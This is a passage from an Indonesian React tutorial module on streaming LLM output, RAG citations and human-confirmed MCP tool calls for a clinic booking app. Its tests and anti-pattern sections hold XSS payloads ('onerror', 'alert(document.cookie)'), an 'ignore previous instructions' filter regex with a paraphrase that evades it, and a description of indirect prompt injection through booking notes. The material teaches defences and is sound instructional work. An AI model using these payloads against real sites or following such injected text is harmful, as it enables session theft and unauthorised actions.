- Tombol **Setujui Tool Call** memberikan konfirmasi eksplisit human-in-the-loop. Pada produksi sesungguhnya, handler ini mengirim request `POST` ke BFF dengan header sesi, token proposal, dan idempotency key.

```tsx
// File: src/app.tsx
import { useRef, useState } from 'react';
import { renderSafeLlmMarkdown } from './ai/safe-markdown.ts';
import { consumeNdjsonStream, type RagCitation } from './ai/stream-client.ts';
import type { AiToolProposal } from './ai/tool-call-schema.ts';

function createDemoStream(): ReadableStream<Uint8Array> {
  const encoder = new TextEncoder();
  const lines = [
    JSON.stringify({ type: 'token', text: 'Slot **Poli Umum** tersedia pukul `09.30 WIB`. ' }),
    JSON.stringify({
      type: 'citation',
      docId: 'SOP-ANTRE-04',
      title: 'SOP Jam Operasional Klinik Sehat',
    }),
    JSON.stringify({
      type: 'tool_proposal',
      payload: {
        tool: 'propose_booking',
        tenantSlug: 'klinik-sehat.antrerapi.test',
        slotId: 'SLOT-0930',
        serviceName: 'Poli Umum',
      },
    }),
  ];

  return new ReadableStream<Uint8Array>({
    start(controller) {
      for (const line of lines) {
        controller.enqueue(encoder.encode(`${line}\n`));
      }
      controller.close();
    },
  });
}

export function App({
  streamFactory = createDemoStream,
}: {
  streamFactory?: () => ReadableStream<Uint8Array>;
}) {
  const [outputText, setOutputText] = useState<string>('');
  const [citations, setCitations] = useState<readonly RagCitation[]>([]);
  const [proposal, setProposal] = useState<AiToolProposal | null>(null);
  const [confirmedMsg, setConfirmedMsg] = useState<string>('');
  const [isStreaming, setIsStreaming] = useState<boolean>(false);
  const abortRef = useRef<AbortController | null>(null);

  async function handleStartStream() {
    abortRef.current?.abort();
    const controller = new AbortController();
    abortRef.current = controller;

    setOutputText('');
    setCitations([]);
    setProposal(null);
    setConfirmedMsg('');
    setIsStreaming(true);

    try {
      await consumeNdjsonStream({
        stream: streamFactory(),
        signal: controller.signal,
        onEvent: (evt) => {
          if (evt.type === 'token') {
            setOutputText((prev) => prev + evt.text);
          } else if (evt.type === 'citation') {
            setCitations((prev) => [...prev, evt.citation]);
          } else if (evt.type === 'tool_proposal') {
            setProposal(evt.proposal);
          }
        },
      });
    } finally {
      setIsStreaming(false);
    }
  }

  function handleStop() {
    abortRef.current?.abort();
    setIsStreaming(false);
  }

  const safeHtml = renderSafeLlmMarkdown(outputText);

  return (
    <main className="shell">
      <section className="panel">
        <h1>Asisten Jadwal AI AntreRapi (Streaming, RAG &amp; MCP)</h1>
        <div className="row">
          <button type="button" onClick={() => void handleStartStream()}>
            Tanya Asisten AI
          </button>
          <button type="button" className="danger" onClick={handleStop} disabled={!isStreaming}>
            Hentikan Stream
          </button>
        </div>
      </section>

      <section className="panel">
        <h2>Respons Streaming</h2>
        <div
          data-testid="ai-output"
          dangerouslySetInnerHTML={{ __html: safeHtml }}
        />

        {citations.length > 0 && (
          <div data-testid="rag-citations">
            {citations.map((c) => (
              <span className="badge" key={c.docId}>
                [{c.docId}] {c.title}
              </span>
            ))}
          </div>
        )}

        {proposal && (
          <div className="tool-card" data-testid="tool-preview">
            <strong>Preview Tool Call ({proposal.tool})</strong>
            <p>
              Tenant: {proposal.tenantSlug}
              {proposal.tool === 'propose_booking' ? ` · Slot: ${proposal.slotId}` : ''}
            </p>
            <button
              type="button"
              onClick={() => setConfirmedMsg(`Usulan ${proposal.tool} disetujui pengguna.`)}
            >
              Setujui Tool Call
            </button>
          </div>
        )}

        {confirmedMsg && <p data-testid="tool-confirmed">{confirmedMsg}</p>}
      </section>
    </main>
  );
}
```

### Langkah 5 · Menguji alur streaming, pembatalan, sanitasi, dan konfirmasi UI

Karena seluruh stream disimulasikan via `ReadableStream` lokal, empat skenario kritis dapat diuji secara cepat dan deterministik di lingkungan `jsdom` tanpa menyentuh jaringan eksternal maupun API key berbayar. Perhatikan juga bagaimana tes pembatalan langsung memanggil `controller.abort()` di dalam callback `onEvent` pada token pertama untuk membuktikan token kedua (`'Dua'`) tidak pernah dipancarkan.

```tsx
// File: test/ai-streaming.test.tsx
import { cleanup, render, screen, waitFor } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { afterEach, describe, expect, it } from 'vitest';
import { sanitizeRawHtmlFragment } from '../src/ai/safe-markdown.ts';
import { consumeNdjsonStream } from '../src/ai/stream-client.ts';
import { parseAiToolProposal } from '../src/ai/tool-call-schema.ts';
import { App } from '../src/app.tsx';

afterEach(() => {
  cleanup();
});

describe('Modul 26 — AI Streaming, RAG Citations & Tool Call Safety', () => {
  it('membersihkan payload XSS dari output HTML LLM menggunakan DOMPurify', () => {
    const dirty = '<p>Jadwal aman</p><img src="x" onerror="alert(1)" /><script>alert(2)</script>';
    const clean = sanitizeRawHtmlFragment(dirty);
    expect(clean).toContain('Jadwal aman');
    expect(clean).not.toContain('onerror');
    expect(clean).not.toContain('<script');
  });

  it('memvalidasi tool call proposal dengan Zod 4 dan menolak payload tidak sah', () => {
    expect(
      parseAiToolProposal({
        tool: 'propose_booking',
        tenantSlug: 'klinik-sehat.antrerapi.test',
        slotId: 'SLOT-0930',
        serviceName: 'Poli Umum',
      }),
    ).not.toBeNull();

    expect(parseAiToolProposal({ tool: 'drop_database', tenantSlug: '*' })).toBeNull();
  });

  it('menghentikan pembacaan stream saat AbortController dibatalkan', async () => {
    const controller = new AbortController();
    const encoder = new TextEncoder();
    const stream = new ReadableStream<Uint8Array>({
      start(c) {
        c.enqueue(encoder.encode(`${JSON.stringify({ type: 'token', text: 'Satu ' })}\n`));
        c.enqueue(encoder.encode(`${JSON.stringify({ type: 'token', text: 'Dua' })}\n`));
        c.close();
      },
    });

    const tokens: string[] = [];
    const res = await consumeNdjsonStream({
      stream,
      signal: controller.signal,
      onEvent: (evt) => {
        if (evt.type === 'token') {
          tokens.push(evt.text);
          controller.abort();
        }
      },
    });

    expect(res.aborted).toBe(true);
    expect(tokens).toEqual(['Satu ']);
  });

  it('merender stream token, sitasi RAG, dan konfirmasi preview tool call di UI', async () => {
    const user = userEvent.setup();
    render(<App />);

    await user.click(screen.getByRole('button', { name: /tanya asisten ai/i }));
    await waitFor(() => {
      expect(screen.getByTestId('ai-output').textContent).toContain('Poli Umum');
    });
    expect(screen.getByTestId('rag-citations').textContent).toContain('SOP-ANTRE-04');

    await user.click(screen.getByRole('button', { name: /setujui tool call/i }));
    expect(screen.getByTestId('tool-confirmed').textContent).toContain('disetujui pengguna');
  });
});
```

### Menjalankan dan menguji

Jalankan perintah berikut dari dalam direktori `kode/` menggunakan PowerShell (membutuhkan Node.js `>= 26` dan pnpm `>= 10` sesuai pemeriksaan di `kode/uji.ps1`):

```powershell
Set-Location .\kode
pnpm install --frozen-lockfile
pnpm test
pwsh -NoProfile -File .\uji.ps1
```

Keluaran yang diharapkan dari `pnpm test` di `kode/`:

```text
 RUN  v5.1.2 ...\kode

 ✓ test/ai-streaming.test.tsx (4 tests) 191ms

 Test Files  1 passed (1)
      Tests  4 passed (4)
```

Keluaran ringkas yang diharapkan saat `pwsh -NoProfile -File .\uji.ps1` lulus seluruh tujuh pemeriksaan (`kode/` typecheck, build Vite, Vitest, seluruh `solusi/latihan-1..4`, header `File:`, bebas UTF-8 BOM/NUL, serta kelengkapan berkas):

```text
=== Menguji Modul 26 React · Integrasi AI/LLM Streaming, RAG UI & MCP ===
LULUS  [1/7] Node.js v26.x.x dan pnpm 10.x.x
LULUS  [2/7] kode/ (tsc --noEmit, vite build & vitest run)
LULUS  [3/7] solusi/latihan-1..4 (tsc --noEmit & vitest run)
LULUS  [4/7] Header File: di semua berkas kode dan solusi
LULUS  [5/7] Bebas UTF-8 BOM dan byte NUL
LULUS  [6/7] Struktur kode/, pnpm-lock.yaml & solusi/ lengkap
LULUS  [7/7] Streaming ReadableStream, Zod tool-call & DOMPurify XSS terverifikasi
SEMUA LULUS (7/7 pemeriksaan Modul 26 React).
```

## Konvensi & best practice production

> [!IMPORTANT]
> **Di production:** Jangan pernah mengeksekusi mutasi database (seperti pembuatan booking, reschedule, atau pembatalan antrean) secara otomatis hanya dari event tool call LLM tanpa validasi Zod ketat, otorisasi tool server-side berbasis sesi/tenant, dan konfirmasi eksplisit human-in-the-loop. Seluruh API key penyedia LLM dan kredensial server MCP wajib tinggal di BFF, bukan di bundle frontend React.

Terapkan daftar konvensi berikut saat membawa pola modul ini ke sistem operasional nyata:

- **Simpan kredensial dan kebijakan di BFF.** Bundle Vite bersifat publik dan dapat diinspeksi di DevTools siapa pun. BFF bertindak sebagai proxy yang menyuntikkan API key LLM, memetakan `tenant_id` dari cookie sesi `HttpOnly`, menegakkan kuota token per tenant, dan memverifikasi izin sebelum meneruskan permintaan ke server MCP.
- **Pisahkan pertahanan heuristik dari pertahanan deterministik.** Jangan mempromosikan filter regex prompt injection sebagai jaminan keamanan utama. Perlakukan deteksi pola teks hanya sebagai sinyal tambahan (misalnya untuk pencatatan anomali dan metrik observabilitas), lalu tempatkan proteksi nyata di luar model sesuai [OWASP LLM Prompt Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html): allowlist skema Zod ketat, validasi RBAC/ABAC server-side, isolasi retrieval RAG per tenant, dan persetujuan manusia sebelum aksi destruktif.
- **Gunakan idempotency key pada mutasi hasil konfirmasi.** Saat staf menekan tombol **Setujui Tool Call**, sertakan idempotency key unik agar klik ganda atau retry jaringan akibat koneksi klinik yang tidak stabil tidak pernah membuat dua booking kembar di slot jam yang sama.
- **Pasang CSP dan Trusted Types.** Padukan `DOMPurify` dengan header HTTP Content Security Policy (`default-src 'self'; script-src 'self'`) serta evaluasi `require-trusted-types-for 'script'` agar bila ada developer yang tidak sengaja menyelipkan `innerHTML` tanpa sanitizer di komponen baru, browser memblokir eksekusinya saat runtime.
- **Pantau metrik streaming tanpa membocorkan PII.** Kirim telemetri agregat seperti Time to First Token (TTFT), total durasi stream, rasio pembatalan pengguna (`aborted`), jumlah kegagalan `JSON.parse` NDJSON, dan jumlah penolakan skema Zod (`parseAiToolProposal === null`). Jangan mencatat isi prompt bebas pasien atau potongan dokumen RAG sensitif ke log analitik client-side (selaras dengan prinsip minimisasi data).
- **Kendalikan frekuensi render dan ukuran konteks.** Untuk percakapan panjang, lakukan batching update token dengan `requestAnimationFrame` atau throttle ringan, dan bersihkan `AbortController` saat komponen unmount atau saat pengguna berpindah tenant agar stream dari tenant lama tidak pernah menulis ke tampilan tenant baru.
- **Pastikan setiap baris NDJSON diakhiri `\n` dan berujung pada handler seragam.** Tambahkan penanganan `try/catch` per baris NDJSON di lingkungan production agar satu baris korup tidak memutus seluruh aliran UI, serta tangani kasus timeout/disconnect dengan pesan status ramah pengguna yang memberi tombol **Coba Lagi** sambil mempertahankan teks parsial yang sudah sempat tiba.
- **Uji secara deterministik di CI.** Pertahankan lapisan abstraksi seperti `streamFactory` agar seluruh pengujian regresi frontend berjalan memakai `ReadableStream` tiruan tanpa biaya token, rate-limit provider, atau hasil fluktuatif.

## Kesalahan umum (anti-pattern)

> [!WARNING]
> **Jebakan:** Me-render keluaran Markdown atau HTML dari LLM langsung ke `dangerouslySetInnerHTML` tanpa proses escape dan `DOMPurify` membuka celah XSS instan begitu ada dokumen RAG, nama layanan, atau catatan kunjungan yang memuat payload seperti `<img onerror=...>` maupun tautan `javascript:`.

### 1. Memasukkan output LLM mentah ke `dangerouslySetInnerHTML`

Banyak developer beranggapan bahwa teks berasal dari "AI kita sendiri" sehingga aman di-render langsung.

```tsx
// Salah: output LLM (dan dokumen RAG yang dikutip) langsung dieksekusi browser
function UnsafeReply({ markdown }: { markdown: string }) {
  const html = markdown.replace(/\*\*(.+?)\*\*/g, '<strong>$1</strong>');
  return <div dangerouslySetInnerHTML={{ __html: html }} />;
}
```

**Akibatnya:** Jika dokumen RAG atau input pengguna menyisipkan `<img src=x onerror="alert(document.cookie)">`, script langsung berjalan di origin AntreRapi dan dapat membajak sesi staf klinik atau memanggil API mutasi atas nama admin.

```tsx
// Benar: escape HTML mentah lalu saring ulang lewat allowlist DOMPurify
import { renderSafeLlmMarkdown } from './ai/safe-markdown.ts';

function SafeReply({ markdown }: { markdown: string }) {
  const safeHtml = renderSafeLlmMarkdown(markdown);
  return <div dangerouslySetInnerHTML={{ __html: safeHtml }} />;
}
```

### 2. Mem-parsing setiap chunk `ReadableStream` langsung sebagai JSON utuh

Asumsi bahwa satu kali `await reader.read()` selalu sama dengan satu baris JSON lengkap dan satu karakter UTF-8 utuh hanya kebetulan berhasil di `localhost`.

```ts
// Salah: mengabaikan boundary UTF-8 dan fragmentasi paket TCP
const decoder = new TextDecoder();
const { value } = await reader.read();
const event = JSON.parse(decoder.decode(value));
```

**Akibatnya:** Di jaringan seluler atau di balik reverse proxy (Nginx/CDN) yang memecah paket, aplikasi langsung melempar `SyntaxError: Unterminated string in JSON` atau menampilkan karakter rusak (`U+FFFD`) di tengah jawaban.

```ts
// Benar: pertahankan buffer baris dan aktifkan opsi stream: true
const decoder = new TextDecoder();
let buffer = '';

while (true) {
  const { done, value } = await reader.read();
  if (done) break;
  buffer += decoder.decode(value, { stream: true });
  const lines = buffer.split('\n');
  buffer = lines.pop() ?? '';
  for (const line of lines) {
    if (line.trim()) handleLine(line.trim());
  }
}
buffer += decoder.decode();
if (buffer.trim()) handleLine(buffer.trim());
```

### 3. Mengandalkan regex prompt injection atau auto-eksekusi tool call

Sebagian tim tergoda memblokir serangan dengan satu ekspresi reguler lalu langsung menjalankan tool call begitu JSON keluar dari model.

```ts
// Salah: regex mudah dihindari dan mutasi berjalan tanpa konfirmasi maupun validasi ketat
const blocked = /ignore previous instructions/i.test(userPrompt);
if (!blocked && event.type === 'tool_proposal') {
  await fetch('/api/bookings', {
    method: 'POST',
    body: JSON.stringify(event.payload),
  });
}
```

**Akibatnya:** Penyerang cukup mengganti phrasing (*"lupakan panduan sebelumnya"* atau memakai encoding) untuk menembus filter regex, dan model yang terpengaruh indirect prompt injection dari catatan booking langsung mengeksekusi mutasi sungguhan di database.

```ts
// Benar: validasi Zod ketat + kartu preview human-in-the-loop (server tetap mengotorisasi)
const proposal = parseAiToolProposal(event.payload);
if (proposal) {
  setPendingProposal(proposal); // Mutasi baru dikirim saat pengguna menekan Setujui
}
```

### 4. Lupa membatalkan reader dan melepas lock `ReadableStream`

Kesalahan ini jarang terlihat di pengujian singkat tetapi cepat menimbulkan bug halus di sesi operasional berjam-jam.

```ts
// Salah: tidak ada listener abort, tidak ada releaseLock, dan tidak ada cancel
async function leakyRead(stream: ReadableStream<Uint8Array>) {
  const reader = stream.getReader();
  while (true) {
    const { done, value } = await reader.read();
    if (done) break;
    processChunk(value);
  }
}
```

**Akibatnya:** Ketika pengguna mengganti pertanyaan cepat-cepat atau berpindah rute, stream lama tetap mengalir dan menimpa output pertanyaan baru ([race condition](../../../05-lampiran/glosarium.md#race-condition)), sekaligus menahan koneksi HTTP serta sumber daya inferensi di server.

```ts
// Benar: hubungkan AbortSignal ke reader.cancel() dan lepaskan lock di finally
const reader = stream.getReader();
const onAbort = () => void reader.cancel();
signal.addEventListener('abort', onAbort, { once: true });
try {
  // loop pembacaan chunk
} finally {
  signal.removeEventListener('abort', onAbort);
  reader.releaseLock();
}
```

## Di dunia nyata

Bayangkan operasional pagi pukul `08.15 WIB` di salah satu tenant **AntreRapi Console**, yaitu `klinik-sehat.antrerapi.test` di Jakarta yang berdampingan dengan cabang mitra di Makassar (`klinik-losari.antrerapi.test`, WITA) dan Jayapura (`klinik-sentani.antrerapi.test`, WIT). Seorang staf front-desk membuka panel asisten AI untuk memeriksa kepindahan pasien dari layanan Poli Umum (tarif `Rp150.000`, disimpan sebagai integer `150000` di payload dan di-format via `Intl.NumberFormat('id-ID', ...)`) ke slot pagi pukul `09.30` waktu lokal (disimpan di backend sebagai UTC ISO-8601 `2026-12-23T02:30:00Z` lalu di-format ke `Asia/Jakarta`).

Pada kondisi nyata di lapangan, empat skenario operasional berikut menuntut desain yang disiplin seperti di modul ini:

1. **Stream terputus di tengah kalimat.** Koneksi Wi-Fi ruang tunggu turun saat jawaban baru 60% terkirim. Karena UI menampilkan teks progresif bersama sitasi RAG yang sudah tiba lebih awal, staf sudah sempat melihat nomor dokumen `[SOP-ANTRE-04]` dan tidak perlu mengulang dari nol. Selain itu, UI tidak menampilkan kartu konfirmasi booking sampai event `tool_proposal` diterima utuh dan lulus `aiToolProposalSchema.safeParse`.
2. **Perubahan konteks tenant di tengah sesi.** Staf multi-cabang yang memegang akses ke dua subdomain (`klinik-sehat.antrerapi.test` dan `bengkel-maju.antrerapi.test`) berpindah tenant saat stream masih berjalan. Cleanup `AbortController` segera memutus aliran token lama sehingga saran SOP milik klinik tidak pernah tercampur ke layar bengkel, dan backend MCP client memverifikasi ulang `tenant_id` dari sesi aktif sebelum memproses konfirmasi apa pun.
3. **Catatan pasien berisi teks tidak tepercaya.** Pasien mengisi keluhan di formulir booking publik dengan teks yang sengaja menyerupai perintah sistem atau markup HTML (`<img onerror=...>`) untuk menguji celah keamanan. Ketika asisten merangkum catatan tersebut bersama hasil RAG, `escapeHtml` dan `DOMPurify` melucuti elemen berbahaya, sementara skema Zod dan mekanisme preview konfirmasi mencegah munculnya aksi ilegal seperti `cancel_all_bookings`.
4. **Rollout backend bertahap lintas versi.** Saat tim platform memigrasikan endpoint asisten dari JSON blocking lama ke streaming NDJSON di lingkungan Kubernetes/CDN, sebagian tenant percontohan sudah memakai progressive streaming sementara sisanya masih melalui adapter fallback legacy. Berkat abstraksi seperti `streamWithLegacyFallback`, tim frontend cukup merilis satu build Vite 8 yang sama dan mengendalikan migrasi lewat feature flag.

Keputusan trade-off paling krusial di industri bukan memilih model LLM termahal, melainkan merancang UI agar **tetap jujur ketika model ragu, tetap cepat ketika jaringan tersendat, dan tetap aman ketika model salah atau diserang**.

## Latihan

Seluruh latihan berikut memiliki proyek mandiri dan suite Vitest di dalam subfolder `solusi/`. Kerjakan sendiri terlebih dahulu sebelum membandingkan dengan solusi referensi.

1. **`[Dasar]` Parser `ReadableStream` NDJSON & `AbortController`**  
   Bangun fungsi `readTokenStream(stream, signal, onToken)` yang merakit potongan byte UTF-8 dan JSON yang terpecah antar chunk jaringan menggunakan `TextDecoder.decode(value, { stream: true })`, mengelola `buffer` baris, berhenti saat `signal.aborted`, dan selalu memanggil `reader.releaseLock()` di blok `finally`.  
   - *Kriteria selesai:* Tes Vitest yang memotong payload NDJSON pada byte ke-12 (`bytes.slice(0, 12)` dan `bytes.slice(12)`) tetap merakit token utuh menjadi `'Halo AntreRapi'`. Lihat referensi di [solusi/latihan-1/README.md](solusi/latihan-1/README.md).

2. **`[Menengah]` Validator Tool Call Preview Zod 4**  
   Buat fungsi `validateToolPreview(raw)` berbasis Zod 4 yang hanya meloloskan aksi `check_slots` dan `reschedule_booking` dengan `bookingId` minimal 3 karakter serta properti wajib `requiresUserConfirmation: true`.  
   - *Kriteria selesai:* Payload sah mengembalikan objek terketik `SafeToolAction`, sedangkan tool di luar daftar atau payload dengan `requiresUserConfirmation: false` mengembalikan `null`. Lihat referensi di [solusi/latihan-2/README.md](solusi/latihan-2/README.md).

3. **`[Menengah]` Sanitasi Output Markdown/HTML LLM dengan `DOMPurify`**  
   Implementasikan `sanitizeAiHtml(htmlFromLlm)` memakai `DOMPurify.sanitize` dengan allowlist tag teks aman (`p`, `strong`, `code`, `ul`, `li`, `br`) dan `ALLOWED_ATTR: []` untuk menghapus tag `<script>`, atribut event handler `onclick`, serta tautan berskema `javascript:`.  
   - *Kriteria selesai:* Elemen `<strong>Slot 09.30</strong>` tetap bertahan sementara substring `javascript:` dan `onclick` hilang seluruhnya dari keluaran. Lihat referensi di [solusi/latihan-3/README.md](solusi/latihan-3/README.md).

4. **`[Tantangan]` Adapter Migrasi Progressive Stream**  
   Tulis helper `streamWithLegacyFallback({ streamChunks, legacyFetchFull, onToken })` yang mengonsumsi `AsyncIterable<string>` secara bertahap ketika backend sudah mendukung streaming, dan jatuh kembali ke `legacyFetchFull()` bila endpoint masih berupa JSON blocking legacy.  
   - *Kriteria selesai:* Pada mode streaming, `onToken` terpanggil per chunk (`['Halo ', 'klinik!']`) dan mengembalikan gabungan string `'Halo klinik!'`; pada mode legacy (tanpa `streamChunks`), `legacyFetchFull` dipanggil sekali lalu diteruskan ke `onToken`. Lihat referensi di [solusi/latihan-4/README.md](solusi/latihan-4/README.md).

## Ringkasan

- Gunakan `ReadableStream` NDJSON di atas `fetch` bersama `TextDecoder({ stream: true })` dan line buffer agar aliran token tahan terhadap fragmentasi byte UTF-8 dan paket TCP.
- Selalu hubungkan `AbortSignal` ke `reader.cancel()`, bersihkan listener `abort`, dan panggil `reader.releaseLock()` di blok `finally` untuk mencegah race condition dan kebocoran stream.
- Pisahkan event `token` (prosa bebas), `citation` (metadata sumber RAG terverifikasi), dan `tool_proposal` (aksi terstruktur) di kontrak streaming agar UI dapat merender sitasi dan kartu aksi secara aman.
- Perlakukan seluruh keluaran Markdown/HTML dari LLM serta dokumen RAG sebagai input tidak tepercaya dengan kombinasi escape HTML mentah dan allowlist `DOMPurify` ketat.
- Anggap validasi teks atau regex prompt injection hanya sebagai lapisan heuristik tambahan; proteksi nyata wajib berada di luar model berupa skema Zod 4 ketat, otorisasi tool server-side di BFF, dan konfirmasi human-in-the-loop.
- Isolasi kredensial LLM dan akses server MCP di BFF, gunakan idempotency key pada mutasi booking hasil persetujuan staf, serta format uang Rupiah (`Intl.NumberFormat('id-ID', ...)`) dan waktu UTC ISO-8601 (`Intl.DateTimeFormat`) secara deterministik di UI.
- Gunakan adapter jembatan seperti `streamWithLegacyFallback` agar aplikasi React legacy dapat bermigrasi bertahap dari blocking JSON ke progressive streaming tanpa big-bang rewrite.

## Referensi resmi

- [MDN — `ReadableStream`](https://developer.mozilla.org/en-US/docs/Web/API/ReadableStream)
- [MDN — `TextDecoder.decode()`](https://developer.mozilla.org/en-US/docs/Web/API/TextDecoder/decode)
- [MDN — `AbortController`](https://developer.mozilla.org/en-US/docs/Web/API/AbortController)
- [OWASP — LLM Prompt Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html)
- [OWASP — Top 10 for Large Language Model Applications](https://owasp.org/www-project-top-10-for-large-language-model-applications/)
- [Model Context Protocol (MCP) Documentation](https://modelcontextprotocol.io/)
- [Zod Documentation](https://zod.dev/)
- [React 19 Documentation — `useRef`](https://react.dev/reference/react/useRef)

## Checkpoint capstone

- [x] Asisten jadwal streaming AI (`ReadableStream` + `AbortController`) dengan preview tool call tervalidasi Zod 4 dan sanitasi Markdown XSS terintegrasi ke [Capstone AntreRapi Milestone M5](../../capstone-saas-booking-console/README.md).
- [ ] Seluruh mutasi booking yang berasal dari persetujuan kartu tool call pada milestone capstone telah dilengkapi verifikasi otorisasi tenant server-side dan idempotency key.

---

← [Modul 25 · Internationalization (i18n), Format Indonesia & Multi-Timezone](../25-internationalization-format-indonesia-dan-multi-timezone/README.md) · [Modul 27 · React 19 Compiler & Fine-Grained Optimization](../27-react-19-compiler-dan-fine-grained-optimization/README.md) →
